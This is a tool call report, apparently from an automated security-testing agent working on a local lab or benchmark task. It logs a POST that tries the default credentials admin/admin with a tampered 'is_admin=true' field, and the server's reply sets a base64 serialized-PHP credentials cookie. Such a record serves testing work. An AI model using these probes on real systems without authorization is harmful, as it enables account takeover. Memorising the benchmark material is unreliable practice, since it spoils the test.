# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: test_is_admin_true_param
- **Call ID**: 3IdNXTQVqCPEoc3KQ7xIsTLZvHH

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username=admin&password=admin&is_admin=true
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32784/index.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32784/index.php)
[info] request packet (292 bytes):
POST /index.php HTTP/1.1
Host: 127.0.0.1:32784
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 43

username=admin&password=admin&is_admin=true
[info] remote 127.0.0.1:32784 is open
[info] dns: 186ns, connect: 219.541µs, server: 1.36237ms, total: 1.942508ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] response packet [size:297] saved to /home/djx/yakit-projects/temp/http-response-3074513438.txt
[info] response packet (297 bytes):
HTTP/1.1 302 Found
Date: Thu, 03 Dec 2026 11:48:45 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Set-Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtzOjU6ImFkbWluIjt9
Location: index.php
Content-Type: text/html; charset=UTF-8
Content-Length: 0


``````````

## STDERR

(empty)
